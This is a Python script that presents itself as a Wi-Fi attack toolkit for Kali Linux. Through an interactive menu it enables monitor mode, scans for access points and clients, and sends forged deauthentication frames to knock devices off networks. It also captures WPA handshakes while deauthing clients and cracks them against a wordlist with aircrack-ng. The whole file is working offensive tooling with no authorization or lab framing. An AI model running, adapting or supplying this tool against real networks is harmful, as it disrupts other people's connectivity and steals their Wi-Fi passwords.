#!/usr/bin/env python3
"""
wifi.py — wifi attack toolkit for Kali (interactive menu)
monitor mode / AP discovery / deauth / handshake capture / handshake crack
Requires: aircrack-ng suite, scapy (pip3 install scapy)
Run: python3 wifi.py
"""

import os
import signal
import subprocess
import sys
import time

try:
    from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp, conf
    conf.verb = 0
    HAVE_SCAPY = True
except ImportError:
    HAVE_SCAPY = False

# ---------- helpers ----------

def run(cmd, check=True, capture=False):
    r = subprocess.run(cmd, shell=False, check=check,
                       stdout=subprocess.PIPE if capture else None,
                       stderr=subprocess.PIPE if capture else None,
                       text=True if capture else None)
    return r.stdout if capture else None

def ask(prompt, default=None):
    """Ask a question, return default on empty input."""
    s = input(prompt).strip()
    return s if s else default

def ask_int(prompt, default):
    s = ask(prompt, "")
    try:
        return int(s) if s else default
    except ValueError:
        return default

def pick_wireless_iface():
    """List wireless interfaces, let user pick one."""
    out = run(["iw", "dev"], capture=True, check=False)
    ifaces = []
    for line in (out or "").splitlines():
        line = line.strip()
        if line.startswith("Interface"):
            ifaces.append(line.split()[1])
    if not ifaces:
        print("[!] no wireless interfaces found")
        return None
    print("\n[*] wireless interfaces:")
    for i, name in enumerate(ifaces, 1):
        mode = "monitor" if "mon" in name else "managed"
        print(f" {i}) {name} ({mode})")
    n = ask_int(f"pick interface [1-{len(ifaces)}] (default 1): ", 1)
    if 1 <= n <= len(ifaces):
        return ifaces[n - 1]
    return None

# ---------- core actions ----------

def set_monitor():
    iface = pick_wireless_iface()
    if not iface:
        return None
    print("[*] airmon-ng check kill (network managers pause) ...")
    run(["airmon-ng", "check", "kill"], check=False)
    run(["ip", "link", "set", iface, "down"])
    run(["iw", "dev", iface, "set", "monitor", "monitor"], check=False)
    run(["ip", "link", "set", iface, "up"])
    mon = iface + "mon" if os.path.exists(f"/sys/class/net/{iface}mon") else iface
    print(f"[+] monitor iface: {mon}")
    return mon

def scan(mon):
    time_s = ask_int("scan seconds (default 20): ", 20)
    csv_out = "apscan"
    args = ["airodump-ng", mon, "-w", csv_out, "--write-interval", "1",
            "--output-format", "csv"]
    proc = subprocess.Popen(args, stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
    try:
        time.sleep(time_s)
    finally:
        proc.send_signal(signal.SIGINT)
        proc.wait()

    csv_file = csv_out + "-01.csv"
    if not os.path.exists(csv_file):
        print("[!] no csv produced — check interface and rfkill")
        return None

    aps, clients = [], []
    section = 0
    with open(csv_file, errors="replace") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            if "Station MAC" in line:
                section = 1
                continue
            p = [x.strip() for x in line.split(",")]
            if section == 0 and len(p) >= 14:
                if p[0] and p[0].lower() != "bssid":
                    aps.append({"bssid": p[0], "channel": p[3],
                                "privacy": p[5], "power": p[8],
                                "essid": p[13]})
            elif section == 1 and len(p) >= 6:
                if p[0] and p[0].lower() != "station mac":
                    clients.append({"station": p[0],
                                    "ap": p[5] if p[5] != "(not associated)" else None})
    os.remove(csv_file)

    print(f"\n{'#':<3}{'BSSID':<19}{'CH':<4}{'ENC':<10}{'PWR':<6}ESSID")
    for i, a in enumerate(aps, 1):
        print(f"{i:<3}{a['bssid']:<19}{a['channel']:<4}{a['privacy']:<10}"
              f"{a['power']:<6}{a['essid']}")
    print(f"[*] {len(clients)} stations seen (deauth targets)")
    return {"aps": aps, "clients": clients}

def pick_ap(aps):
    """Pick an AP from the scan list by number."""
    if not aps:
        print("[!] nothing to pick — run scan first")
        return None
    n = ask_int(f"pick AP [1-{len(aps)}]: ", 0)
    if 1 <= n <= len(aps):
        return aps[n - 1]
    return None

def deauth(mon, bssid, client=None, count=10, interval=0.2):
    if not HAVE_SCAPY:
        print("[!] scapy missing: pip3 install scapy")
        return False
    dst = client if client else "ff:ff:ff:ff:ff:ff"
    pkt = RadioTap() / Dot11(addr1=dst, addr2=bssid, addr3=bssid) / \
        Dot11Deauth(reason=7)
    print(f"[*] deauth {count} -> dst={dst} bssid={bssid}")
    sendp(pkt, inter=interval, count=count, iface=mon, verbose=False)
    return True

def do_deauth(mon):
    bssid = ask("target BSSID (blank = scan+pick): ", "")
    client = None
    if not bssid:
        res = scan(mon)
        if not res:
            return
        ap = pick_ap(res["aps"])
        if not ap:
            return
        bssid = ap["bssid"]
        if res["clients"]:
            print("\n[*] stations seen:")
            for i, c in enumerate(res["clients"], 1):
                print(f" {i}) {c['station']}")
            n = ask_int("pick station to deauth (0 = broadcast all): ", 0)
            if 1 <= n <= len(res["clients"]):
                client = res["clients"][n - 1]["station"]
    count = ask_int("deauth count (default 10): ", 10)
    deauth(mon, bssid, client=client, count=count)

def do_capture(mon):
    bssid = ask("target BSSID (blank = scan+pick): ", "")
    channel = None
    client = None
    if bssid:
        channel = ask_int("channel (default 6): ", 6)
    else:
        res = scan(mon)
        if not res:
            return
        ap = pick_ap(res["aps"])
        if not ap:
            return
        bssid = ap["bssid"]
        channel = int(ap["channel"]) if ap["channel"].isdigit() else 6
    time_s = ask_int("capture seconds (default 60): ", 60)
    out = ask("output file name (default 'handshake'): ", "handshake")
    print(f"[*] capturing {bssid} ch{channel}, deauth every 15s for {time_s}s")
    args = ["airodump-ng", mon, "-c", str(channel),
            "--bssid", bssid, "-w", out]
    proc = subprocess.Popen(args, stdout=subprocess.DEVNULL,
                            stderr=subprocess.DEVNULL)
    time.sleep(3)
    cap = out + "-01.cap"
    t0 = time.time()
    while time.time() - t0 < time_s:
        deauth(mon, bssid, client=client, count=5)
        time.sleep(15)
    proc.send_signal(signal.SIGINT)
    proc.wait()
    r = subprocess.run(["aircrack-ng", cap], capture_output=True, text=True)
    got = "1 handshake" in r.stdout
    print(f"[{'+' if got else '!'}] handshake "
          f"{'CAPTURED' if got else 'not yet — rerun with more time/clients'}")
    print(f" file: {cap}")

def do_crack():
    cap = ask("capture .cap file (default 'handshake-01.cap'): ",
              "handshake-01.cap")
    if not os.path.exists(cap):
        print(f"[!] no cap file: {cap}")
        return
    default_wl = "/usr/share/wordlists/rockyou.txt"
    if os.path.exists(default_wl):
        wordlist = ask(f"wordlist (default {default_wl}): ", default_wl)
    else:
        wordlist = ask("path to wordlist: ", "")
    if not wordlist or not os.path.exists(wordlist):
        print(f"[!] no wordlist: {wordlist}")
        return
    bssid = ask("bssid filter (blank = all): ", "")
    args = ["aircrack-ng", "-w", wordlist, "-b", bssid, cap] if bssid else \
        ["aircrack-ng", "-w", wordlist, cap]
    r = subprocess.run(args, capture_output=True, text=True)
    for line in r.stdout.splitlines():
        if "KEY FOUND" in line:
            key = line.split("[", 1)[1].split("]")[0] if "[" in line else line
            print(f"[+] KEY FOUND: {key}")
            return
    print("[-] not in this wordlist — bigger list or rules:")
    print(" aircrack-ng -w rockyou.txt --fork=4 capture.cap")
    print(" john --wordlist=rockyou.txt --rules handshake.hccapx")

# ---------- menu ----------

MENU = """
--- wifi toolkit ---
1) toggle monitor mode
2) scan for networks
3) deauth a target
4) capture handshake
5) crack a handshake
0) quit
"""

def main():
    mon = None
    while True:
        if mon:
            print(f"\n[monitor iface: {mon}]")
        print(MENU)
        c = input("choice: ").strip()
        if c == "0":
            break
        elif c == "1":
            mon = set_monitor()
        elif c == "2":
            if not mon:
                print("[!] monitor mode first (option 1)")
                continue
            scan(mon)
        elif c == "3":
            if not mon:
                print("[!] monitor mode first (option 1)")
                continue
            do_deauth(mon)
        elif c == "4":
            if not mon:
                print("[!] monitor mode first (option 1)")
                continue
            do_capture(mon)
        elif c == "5":
            do_crack()
        else:
            print("[?] 0-5 only")

if __name__ == "__main__":
    main()
